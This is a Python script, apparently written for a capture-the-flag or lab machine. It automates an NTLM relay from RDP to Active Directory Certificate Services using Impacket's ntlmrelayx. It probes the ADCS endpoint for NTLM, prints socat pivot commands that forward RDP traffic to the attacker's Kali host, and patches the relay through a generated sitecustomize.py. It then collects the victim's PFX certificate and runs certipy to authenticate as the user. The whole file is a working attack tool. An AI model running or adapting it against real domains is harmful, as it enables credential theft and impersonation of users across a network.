#!/usr/bin/env python3
"""RDPWEAVER - orchestrate Impacket RDP-to-ADCS NTLM relay in labs."""

from __future__ import annotations

import argparse
import http.client
import ssl
import os
import shlex
import shutil
import socket
import subprocess
import sys
import tempfile
import time
from pathlib import Path
from urllib.parse import urlparse

VERSION = "2.0.0"


def probe_adcs(host: str, port: int, path: str) -> tuple[bool, str]:
    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    client = http.client.HTTPSConnection(host, port, timeout=20, context=context)
    try:
        client.request("GET", path, headers={"User-Agent": f"RDPWEAVER/{VERSION}"})
        response = client.getresponse()
        response.read()
        offered = ", ".join(value for key, value in response.getheaders()
                            if key.lower() == "www-authenticate")
        return response.status == 401 and "NTLM" in offered.upper(), f"HTTP {response.status}; auth={offered or 'none'}"
    finally:
        client.close()


class C:
    P = "\033[95m"; C = "\033[96m"; G = "\033[92m"
    Y = "\033[93m"; R = "\033[91m"; D = "\033[2m"; X = "\033[0m"

    @classmethod
    def off(cls):
        for key in ("P", "C", "G", "Y", "R", "D", "X"):
            setattr(cls, key, "")


def banner():
    print(fr"""
{C.P}  ____  ____  ______        _______    ___ __     _______ ____
 |  _ \|  _ \|  _ \ \      / | ____|  / \  \ \   / | ____|  _ \
 | |_) | | | | |_) \ \ /\ / /|  _|   / _ \  \ \ / /|  _| | |_) |
 |  _ <| |_| |  __/ \ V  V / | |___ / ___ \  \ V / | |___|  _ <
 |_| \_|____/|_|     \_/\_/  |_____/_/   \_\  \_/  |_____|_| \_\
{C.C}           RDPWEAVER v{VERSION} · AraizCorp Security Research
{C.D}           RDP CredSSP/NTLM → ADCS Web Enrollment relay
{C.X}""")


def log(symbol, colour, text):
    print(f"  {colour}[{symbol}]{C.X} {text}")


def find_relay_binary() -> str | None:
    for name in ("impacket-ntlmrelayx", "ntlmrelayx.py"):
        path = shutil.which(name)
        if path:
            return path
    return None


def port_available(host: str, port: int) -> bool:
    family = socket.AF_INET6 if ":" in host else socket.AF_INET
    sock = socket.socket(family, socket.SOCK_STREAM)
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((host, port))
        return True
    except OSError:
        return False
    finally:
        sock.close()


def tcp_reachable(host: str, port: int, timeout: float = 3.0) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def build_command(args, relay: str) -> list[str]:
    command = [
        relay,
        "-ip", args.listen_ip,
        "--rdp-port", str(args.listen_port),
        "-t", args.adcs_url,
        "--adcs",
        "--template", args.template,
        "-l", str(args.loot_dir),
        "--no-smb-server",
        "--no-http-server",
        "--no-wcf-server",
        "--no-raw-server",
        "--no-rpc-server",
        "--no-winrm-server",
        "--no-mssql-server",
    ]
    if args.debug:
        command.append("-debug")
    return command


def show_pfx_next_steps(loot_dir: Path, domain: str | None, dc_ip: str | None):
    pfx_files = sorted(loot_dir.rglob("*.pfx"))
    if not pfx_files:
        log("!", C.Y, f"No PFX found yet in {loot_dir}")
        return
    print(f"\n  {C.G}[CERTIFICATES]{C.X}")
    for pfx in pfx_files:
        print(f"    {pfx}")
        certipy = shutil.which("certipy-ad") or shutil.which("certipy") or "certipy-ad"
        cmd = [certipy, "auth", "-pfx", str(pfx)]
        if domain:
            cmd += ["-domain", domain]
        if dc_ip:
            cmd += ["-dc-ip", dc_ip]
        print("    next: " + shlex.join(cmd))


CSR_COMPAT = r'''# Loaded automatically by Python before ntlmrelayx starts.
try:
    from OpenSSL import crypto
    if not hasattr(crypto, "X509Req"):
        from impacket.examples.ntlmrelayx.attacks.httpattacks.adcsattack import ADCSAttack
        from cryptography import x509
        from cryptography.hazmat.primitives import hashes, serialization
        from cryptography.x509.oid import NameOID, ObjectIdentifier

        def _der_length(size):
            if size < 128:
                return bytes([size])
            raw = size.to_bytes((size.bit_length() + 7) // 8, "big")
            return bytes([0x80 | len(raw)]) + raw

        def _der_utf8(value):
            raw = value.encode("utf-8")
            return b"\x0c" + _der_length(len(raw)) + raw

        def generate_csr(key, CN, altName, csr_type=crypto.FILETYPE_PEM, altSid=None):
            private_key = key.to_cryptography_key()
            builder = x509.CertificateSigningRequestBuilder().subject_name(
                x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, CN or "")])
            )
            if altName:
                builder = builder.add_extension(
                    x509.SubjectAlternativeName([x509.OtherName(
                        ObjectIdentifier("1.3.6.1.4.1.311.20.2.3"),
                        _der_utf8(altName))]), critical=False)
            csr = builder.sign(private_key, hashes.SHA256())
            encoding = serialization.Encoding.PEM if csr_type == crypto.FILETYPE_PEM else serialization.Encoding.DER
            return csr.public_bytes(encoding)

        ADCSAttack.generate_csr = staticmethod(generate_csr)
except Exception as exc:
    print(f"[RDPWEAVER] CSR compatibility patch failed: {exc}", file=__import__('sys').stderr)
'''


def compatibility_environment():
    try:
        from OpenSSL import crypto
        missing = not hasattr(crypto, "X509Req")
    except ImportError:
        missing = False
    if not missing:
        return None, None
    directory = tempfile.TemporaryDirectory(prefix="rdpweaver-")
    Path(directory.name, "sitecustomize.py").write_text(CSR_COMPAT)
    environment = os.environ.copy()
    old_path = environment.get("PYTHONPATH")
    environment["PYTHONPATH"] = directory.name + (os.pathsep + old_path if old_path else "")
    log("+", C.G, "Enabled cryptography CSR compatibility for modern pyOpenSSL")
    return directory, environment


def authenticate_pfx(pfx: Path, args):
    certipy = shutil.which("certipy-ad") or shutil.which("certipy")
    if not certipy or not args.domain or not args.dc_ip or args.no_auth:
        if not certipy and not args.no_auth:
            log("!", C.Y, "Certipy not found. On Kali: sudo apt install certipy-ad")
        return
    username = args.username or pfx.stem
    command = [certipy, "auth", "-pfx", str(pfx), "-dc-ip", args.dc_ip,
               "-ns", args.dc_ip, "-domain", args.domain,
               "-username", username]
    if args.faketime:
        faketime = shutil.which("faketime")
        if faketime:
            command = [faketime, args.faketime, *command]
    print(f"\n  {C.C}[AUTH]{C.X}\n    {shlex.join(command)}\n")
    subprocess.run(command, check=False)


def parse_args():
    parser = argparse.ArgumentParser(
        description="Launch Impacket's RDP listener and relay NTLM to ADCS."
    )
    parser.add_argument("--listen-ip", default="0.0.0.0",
                        help="Kali address receiving the socat connection.")
    parser.add_argument("--listen-port", type=int, default=3389)
    parser.add_argument("--adcs-url", required=True,
                        help="Web Enrollment certfnsh.asp URL.")
    parser.add_argument("--template", default="User")
    parser.add_argument("--loot-dir", type=Path, default=Path("rdpweaver-loot"))
    parser.add_argument("--domain")
    parser.add_argument("--dc-ip")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--debug", action="store_true")
    parser.add_argument("--skip-adcs-probe", action="store_true")
    parser.add_argument("--username", default="david.m")
    parser.add_argument("--faketime", default="+7 hours 8 minutes")
    parser.add_argument("--no-auth", action="store_true")
    parser.add_argument("--no-color", action="store_true")
    return parser.parse_args()


def main():
    args = parse_args()
    if args.no_color or not sys.stdout.isatty():
        C.off()
    banner()

    relay = find_relay_binary()
    if not relay:
        log("-", C.R, "impacket-ntlmrelayx was not found in PATH.")
        raise SystemExit(1)

    try:
        help_result = subprocess.run(
            [relay, "-h"], capture_output=True, text=True, timeout=15,
            check=False,
        )
    except (OSError, subprocess.SubprocessError) as exc:
        log("-", C.R, f"Could not inspect ntlmrelayx: {exc}")
        raise SystemExit(1)
    help_text = help_result.stdout + help_result.stderr
    required = ("--rdp-port", "--adcs", "--template")
    missing = [option for option in required if option not in help_text]
    if missing:
        log("-", C.R, "Impacket lacks: " + ", ".join(missing))
        raise SystemExit(1)
    log("+", C.G, f"Compatible relay found: {relay}")

    parsed = urlparse(args.adcs_url)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        log("-", C.R, "--adcs-url must be a complete HTTP(S) URL.")
        raise SystemExit(2)
    target_port = parsed.port or (443 if parsed.scheme == "https" else 80)
    if tcp_reachable(parsed.hostname, target_port):
        log("+", C.G, f"ADCS endpoint reachable at {parsed.hostname}:{target_port}")
    else:
        log("!", C.Y, "ADCS TCP endpoint is not directly reachable from Kali.")
        log("!", C.Y, "Create an SSH/Ligolo route or local forward first.")

    if parsed.scheme != "https":
        log("-", C.R, "TrustFall exposes Web Enrollment on HTTPS/443; use an https:// URL.")
        raise SystemExit(2)
    if not args.skip_adcs_probe:
        try:
            ok, detail = probe_adcs(parsed.hostname, target_port, parsed.path or "/certsrv/")
        except (OSError, ssl.SSLError, ConnectionError) as exc:
            log("-", C.R, f"ADCS TLS probe failed: {exc}")
            raise SystemExit(1)
        if not ok:
            log("-", C.R, f"ADCS did not advertise NTLM ({detail})")
            raise SystemExit(1)
        log("+", C.G, f"ADCS advertises NTLM over persistent TLS ({detail})")

    if not port_available(args.listen_ip, args.listen_port):
        log("-", C.R, f"{args.listen_ip}:{args.listen_port} is already in use.")
        raise SystemExit(1)
    log("+", C.G, f"RDP listener can bind {args.listen_ip}:{args.listen_port}")

    args.loot_dir.mkdir(parents=True, exist_ok=True)
    command = build_command(args, relay)
    print(f"\n  {C.C}[COMMAND]{C.X}\n    {shlex.join(command)}\n")
    if args.dry_run:
        log("*", C.C, "Dry run complete.")
        return

    print(f"  {C.C}[PIVOT]{C.X} On ticket01, allow and forward only the internal subnet:")
    print("    ufw allow from 192.168.1.0/24 to any port 3389 proto tcp")
    print("    socat -d -d -lf /tmp/socat-rdp.log TCP4-LISTEN:3389,bind=192.168.1.37,reuseaddr,fork TCP4:<KALI_VPN_IP>:3389\n")
    log("*", C.C, "Waiting for david.m's RDP auto-reconnect (normally 20-60 seconds)…")
    compat_dir, compat_env = compatibility_environment()
    existing = set(args.loot_dir.rglob("*.pfx"))
    process = None
    new_pfx = None
    try:
        process = subprocess.Popen(command, env=compat_env)
        while process.poll() is None:
            candidates = set(args.loot_dir.rglob("*.pfx")) - existing
            if candidates:
                new_pfx = sorted(candidates)[0]
                log("+", C.G, f"Certificate collected: {new_pfx}")
                process.terminate()
                try:
                    process.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    process.kill()
                break
            time.sleep(1)
    except KeyboardInterrupt:
        print()
        log("*", C.C, "Relay stopped by operator.")
        if process:
            process.terminate()
    finally:
        if compat_dir:
            compat_dir.cleanup()
        show_pfx_next_steps(args.loot_dir, args.domain, args.dc_ip)
    if new_pfx:
        authenticate_pfx(new_pfx, args)
        return
    raise SystemExit((process.returncode if process else None) or 1)


if __name__ == "__main__":
    main()
